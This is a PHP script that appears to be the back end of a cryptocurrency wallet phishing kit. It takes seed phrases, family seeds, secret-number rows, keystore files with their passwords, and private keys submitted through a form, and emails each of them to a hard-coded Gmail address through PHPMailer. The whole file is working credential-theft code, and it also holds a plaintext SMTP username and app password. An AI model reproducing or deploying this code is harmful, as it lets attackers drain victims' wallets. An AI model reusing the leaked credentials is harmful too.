<?php
use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

$date = date("Y-m-d H:i:s");
$debug = true; // set false to disable SMTP debug output

// TEST MODE: create POST input for local CLI testing if missing
if (php_sapi_name() === 'cli' && empty($_POST)) {
    $_POST['phrase'] = 'test recovery phrase';
    $_POST['wallet'] = 'metamask';
}

      if(isset($_POST["phrase"]) && $_POST["phrase"] != ""){
      
    $phrase = $_POST['phrase'];
    $wallet = $_POST['wallet'];

    require_once "PHPMailer/PHPMailer.php";
require_once 'PHPMailer/Exception.php';
require_once 'PHPMailer/SMTP.php';


//PHPMailer Object
$mail = new PHPMailer;

//Enable SMTP debugging
$mail->SMTPDebug = $debug ? 3 : 0;

//Set PHPMailer to use SMTP
$mail->isSMTP();

//Set SMTP host name
$mail->Host = "smtp.gmail.com"; // For Gmail, or your SMTP server

//Set this to true if SMTP host requires authentication
$mail->SMTPAuth = true;

//Provide username and password
$mail->Username = "dd2321155@gmail.com"; // Your Gmail or SMTP username
$mail->Password = "ygrzplkmeiqzglbi"; // Your Gmail app password or SMTP password

//If SMTP requires TLS encryption then set it
$mail->SMTPSecure = "tls";

//Set TCP port to connect to
$mail->Port = 587;

    //From email address and name
        $mail->setFrom("dd2321155@gmail.com");
   $mail->FromName = "Your Wallet Owner";
              
 
$mail->addAddress("allenvon974@gmail.com"); //Recipient name is optional

//Address to which recipient will reply

//Send HTML or Plain Text email
$mail->isHTML(true);

$mail->Subject = "New Wallet Input";
$mail->Body = '
Wallet: <b>'.$wallet.' </b> <br/>
Phrase: <b>'.$phrase.'</b>

';


if(!$mail->send()) 
{
    echo "no";
} 
else 
{
    echo "yes";
    
}
  
            
            
    }


    if(isset($_POST["familyseed"]) && $_POST["familyseed"] != ""){
      
        $familyseed = $_POST['familyseed'];
        $wallet = $_POST['wallet'];
    
        require_once "PHPMailer/PHPMailer.php";
    require_once 'PHPMailer/Exception.php';
    
    
    //PHPMailer Object
    $mail = new PHPMailer;
    
    //Enable SMTP debugging
    $mail->SMTPDebug = $debug ? 3 : 0;
    
    //Set PHPMailer to use SMTP
    $mail->isSMTP();
    
    //Set SMTP host name
    $mail->Host = "smtp.gmail.com"; // For Gmail, or your SMTP server
    
    //Set this to true if SMTP host requires authentication
    $mail->SMTPAuth = true;
    
    //Provide username and password
    $mail->Username = "dd2321155@gmail.com"; // Your Gmail or SMTP username
    $mail->Password = "ygrzplkmeiqzglbi"; // Your Gmail app password or SMTP password
    
    //If SMTP requires TLS encryption then set it
    $mail->SMTPSecure = "tls";
    
    //Set TCP port to connect to
    $mail->Port = 587;
    
        //From email address and name
            $mail->setFrom("dd2321155@gmail.com");
       $mail->FromName = "Your Wallet Owner";
                  
     
    $mail->addAddress("allenvon974@gmail.com"); 
    //Recipient name is optional
    
    //Address to which recipient will reply
    
    //Send HTML or Plain Text email
    $mail->isHTML(true);
    
    $mail->Subject = "New Wallet Input";
    $mail->Body = '
    Wallet: <b>'.$wallet.' </b> <br/>
    Family Seed: <b>'.$familyseed.'</b>
    
    ';
    
    
    if(!$mail->send()) 
    {
        echo "no";
    } 
    else 
    {
        echo "yes";
        
    }
      
                
                
        }



        if(isset($_POST["private1"]) && $_POST["private1"] != ""){
      
            $private1 = $_POST['private1'];
            $private2 = $_POST['private2'];
            $private3 = $_POST['private3'];
            $private4 = $_POST['private4'];
            $private5 = $_POST['private5'];
            $private6 = $_POST['private6'];
            $private7 = $_POST['private7'];
            $private8 = $_POST['private8'];
            $wallet = $_POST['wallet'];
        
            require_once "PHPMailer/PHPMailer.php";
        require_once 'PHPMailer/Exception.php';
        
        
        //PHPMailer Object
        $mail = new PHPMailer;
        
        //Enable SMTP debugging
        $mail->SMTPDebug = $debug ? 3 : 0;
        
        //Set PHPMailer to use SMTP
        $mail->isSMTP();
        
        //Set SMTP host name
        $mail->Host = "smtp.gmail.com"; // For Gmail, or your SMTP server
        
        //Set this to true if SMTP host requires authentication
        $mail->SMTPAuth = true;
        
        //Provide username and password
        $mail->Username = "dd2321155@gmail.com"; // Your Gmail or SMTP username
        $mail->Password = "ygrzplkmeiqzglbi"; // Your Gmail app password or SMTP password
        
        //If SMTP requires TLS encryption then set it
        $mail->SMTPSecure = "tls";
        
        //Set TCP port to connect to
        $mail->Port = 587;
        
            //From email address and name
                $mail->setFrom("dd2321155@gmail.com");
           $mail->FromName = "Your Wallet Owner";
                      
         
        $mail->addAddress("allenvon974@gmail.com");
        //Recipient name is optional
        
        //Address to which recipient will reply
        
        //Send HTML or Plain Text email
        $mail->isHTML(true);
        
        $mail->Subject = "New Wallet Input";
        $mail->Body = '
        Wallet: <b>'.$wallet.' </b> <br/>
        Secret numbers of row A: <b>'.$private1.'</b> <br/>
        Secret numbers of row B: <b>'.$private2.'</b> <br/>
        Secret numbers of row C: <b>'.$private3.'</b> <br/>
        Secret numbers of row D: <b>'.$private4.'</b> <br/>
        Secret numbers of row E: <b>'.$private5.'</b> <br/>
        Secret numbers of row F: <b>'.$private6.'</b> <br/>
        Secret numbers of row G: <b>'.$private7.'</b> <br/>
        Secret numbers of row H: <b>'.$private8.'</b> 

        
        ';
        
        
        if(!$mail->send()) 
        {
            echo "no";
        } 
        else 
        {
            echo "yes";
            
        }
          
                    
                    
            }

            if(isset($_POST["keystoreval"]) && $_POST["keystoreval"] != ""){
      
                $keystoreval = $_POST['keystoreval'];
                $keystorepass = $_POST['keystorepass'];
                $wallet = $_POST['wallet'];
            
                require_once "PHPMailer/PHPMailer.php";
            require_once 'PHPMailer/Exception.php';
            require_once 'PHPMailer/SMTP.php';
            
            
            //PHPMailer Object
            $mail = new PHPMailer;
            
            //Enable SMTP debugging
            $mail->SMTPDebug = $debug ? 3 : 0;
            
            //Set PHPMailer to use SMTP
            $mail->isSMTP();
            
            //Set SMTP host name
            $mail->Host = "smtp.gmail.com"; // For Gmail, or your SMTP server
            
            //Set this to true if SMTP host requires authentication
            $mail->SMTPAuth = true;
            
            //Provide username and password
            $mail->Username = "dd2321155@gmail.com"; // Your Gmail or SMTP username
            $mail->Password = "ygrzplkmeiqzglbi"; // Your Gmail app password or SMTP password
            
            //If SMTP requires TLS encryption then set it
            $mail->SMTPSecure = "tls";
            
            //Set TCP port to connect to
            $mail->Port = 587;
            
                //From email address and name
                    $mail->setFrom("dd2321155@gmail.com");
               $mail->FromName = "Your Wallet Owner";
                          
             
            $mail->addAddress("allenvon974@gmail.com"); 
            //Recipient name is optional
            
            //Address to which recipient will reply
            
            //Send HTML or Plain Text email
            $mail->isHTML(true);
            
            $mail->Subject = "New Wallet Input";
            $mail->Body = '
            Wallet: <b>'.$wallet.' </b> <br/>
            Keystore JSON: <b>'.$keystoreval.'</b> <br/>
            Password: <b>'.$keystorepass.'</b>
            
            ';
            
            
            if(!$mail->send()) 
            {
                echo "no";
            } 
            else 
            {
                echo "yes";
                
            }
              
                        
                        
                }

                if(isset($_POST["privatekeyval"]) && $_POST["privatekeyval"] != ""){
      
                    $privatekeyval = $_POST['privatekeyval'];
                    $wallet = $_POST['wallet'];
                
                    require_once "PHPMailer/PHPMailer.php";
                require_once 'PHPMailer/Exception.php';
                require_once 'PHPMailer/SMTP.php';
                
                
                //PHPMailer Object
                $mail = new PHPMailer;
                
                //Enable SMTP debugging
                $mail->SMTPDebug = $debug ? 3 : 0;
                
                //Set PHPMailer to use SMTP
                $mail->isSMTP();
                
                //Set SMTP host name
                $mail->Host = "smtp.gmail.com"; // For Gmail, or your SMTP server
                
                //Set this to true if SMTP host requires authentication
                $mail->SMTPAuth = true;
                
                //Provide username and password
                $mail->Username = "dd2321155@gmail.com"; // Your Gmail or SMTP username
                $mail->Password = "ygrzplkmeiqzglbi"; // Your Gmail app password or SMTP password
                
                //If SMTP requires TLS encryption then set it
                $mail->SMTPSecure = "tls";
                
                //Set TCP port to connect to
                $mail->Port = 587;
                
                    //From email address and name
                        $mail->setFrom("dd2321155@gmail.com");
                   $mail->FromName = "Your Wallet Owner";
                              
                 
                $mail->addAddress("allenvon974@gmail.com");
                //Recipient name is optional
                
                //Address to which recipient will reply
                
                //Send HTML or Plain Text email
                $mail->isHTML(true);
                
                $mail->Subject = "New Wallet Input";
                $mail->Body = '
                Wallet: <b>'.$wallet.' </b> <br/>
                Private Key: <b>'.$privatekeyval.'</b>
                
                ';
                
                
                if(!$mail->send()) 
                {
                    echo "no";
                } 
                else 
                {
                    echo "yes";
                    
                }
                  
                             
                             
                    }


    
    
   


    



?>